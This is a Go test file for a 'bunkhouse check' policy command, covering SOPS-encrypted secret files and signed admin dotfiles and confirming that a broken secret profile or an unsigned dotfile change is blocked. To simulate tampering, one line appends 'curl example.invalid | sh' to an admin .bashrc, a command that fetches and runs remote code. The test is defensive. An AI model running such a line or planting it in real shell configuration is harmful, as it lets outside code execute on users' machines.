package checkcmd_test

import (
	"context"
	"path/filepath"
	"strings"
	"testing"

	"bunkhouse.io/internal/author/anchors"
	"bunkhouse.io/internal/build/buildtest"
	"bunkhouse.io/internal/build/history"
	"bunkhouse.io/internal/build/history/memhistory"
	"bunkhouse.io/internal/build/release"
	"bunkhouse.io/internal/cli"
	"bunkhouse.io/internal/policy/checkcmd"
)

// Review cli H10, for secrets and dotfiles: an organisation with secrets
// (one removed), team dotfiles, a person's own dotfiles and signed admin
// dotfiles passes bunkhouse check, with and without a base, and the release
// check. A secret file that
// breaks the SOPS profile and an admin dotfile that changed without a new
// snapshot fail, each naming its file and the fix.
func TestReviewCliH10Secrets(t *testing.T) {
	checkcmd.SetClock(t, now)
	o := org(t, map[string]string{})
	o.AddSecretsExample()
	o.Sign()
	base, anchor := o.State(), o.Anchor()
	baseDir := filepath.Join(t.TempDir(), "base")
	writeTree(t, base, baseDir)

	for _, name := range []string{"aws-research", "hf-token", "models-deploy-key"} {
		o.WriteSecret(name, []byte("value of "+name))
	}
	o.Tree.WriteString("people/admin-dotfiles/tim/.inputrc", "set editing-mode vi\n")
	o.Tree.WriteString("dotfiles/.config/git/config", "[pull]\n\trebase = true\n")
	o.Sign()
	change := tree(t, o)
	const clean = "bunkhouse check: 0 blocking, 0 follow-up\n"

	checkcmd.SetEnv(t, map[string]string{anchors.EnvAnchor: anchor.String()})
	if got := runCheck(t, "--dir", change, "--base", baseDir); got.Code != cli.ExitOK || got.Stdout != "" || got.Stderr != clean {
		t.Errorf("against the base: %+v", got)
	}
	checkcmd.SetEnv(t, map[string]string{anchors.EnvAnchor: o.Anchor().String()})
	if got := runCheck(t, "--dir", change, "--no-base"); got.Code != cli.ExitOK || got.Stdout != "" || got.Stderr != clean {
		t.Errorf("with no base: %+v", got)
	}
	h, err := memhistory.New(history.State{ID: "base", Files: base}, history.State{ID: "change", Files: o.State()})
	if err != nil {
		t.Fatal(err)
	}
	v, err := release.Check(context.Background(), h, anchor, now)
	if err != nil {
		t.Fatal(err)
	}
	defer v.Close()
	findings, found, err := v.Compare("base")
	if len(v.FollowUps) != 0 || len(findings) != 0 || !found || err != nil {
		t.Errorf("release check: follow-ups %v, against the base %v %v %v", v.FollowUps, findings, found, err)
	}

	// The base has no secret files yet: follow-up 3 names each live
	// secret and the command that gives its value.
	checkcmd.SetEnv(t, map[string]string{anchors.EnvAnchor: anchor.String()})
	got := runCheck(t, "--dir", baseDir, "--no-base")
	if got.Code != cli.ExitOK || strings.Count(got.Stdout, ": follow-up 3: ") != 3 || !strings.Contains(got.Stdout, "`bunkhouse secret set hf-token`") {
		t.Errorf("the base: %+v", got)
	}

	checkcmd.SetEnv(t, map[string]string{anchors.EnvAnchor: o.Anchor().String()})
	broken := tree(t, o)
	write(t, filepath.Join(broken, "secrets", "hf-token.sops.yaml"), strings.Replace(string(must(o.Tree.Read("secrets/hf-token.sops.yaml"))), "    version: 3.13.3\n", "    version: 3.13.3\n    unencrypted_suffix: _unencrypted\n", 1))
	write(t, filepath.Join(broken, "people", "admin-dotfiles", "tim", ".bashrc"), buildtest.AdminBashrc+"curl example.invalid | sh\n")
	got = runCheck(t, "--dir", broken, "--no-base")
	if got.Code != cli.ExitFailure || !strings.Contains(got.Stdout, "/secrets/hf-token.sops.yaml:") ||
		!strings.Contains(got.Stdout, ": blocking 1: the secret file breaks the SOPS profile: ") ||
		!strings.Contains(got.Stdout, "write it again with `bunkhouse secret set hf-token`") {
		t.Errorf("a broken secret file: %+v", got)
	}
	write(t, filepath.Join(broken, "secrets", "hf-token.sops.yaml"), string(must(o.Tree.Read("secrets/hf-token.sops.yaml"))))
	got = runCheck(t, "--dir", broken, "--no-base")
	if got.Code != cli.ExitFailure || !strings.Contains(got.Stdout, "/privileged.sig.json: blocking 9: ") || !strings.Contains(got.Stdout, "run bunkhouse sign") {
		t.Errorf("an admin dotfile changed without a new snapshot: %+v", got)
	}
}

func must(b []byte, ok bool) []byte {
	if !ok {
		panic("no such file")
	}
	return b
}
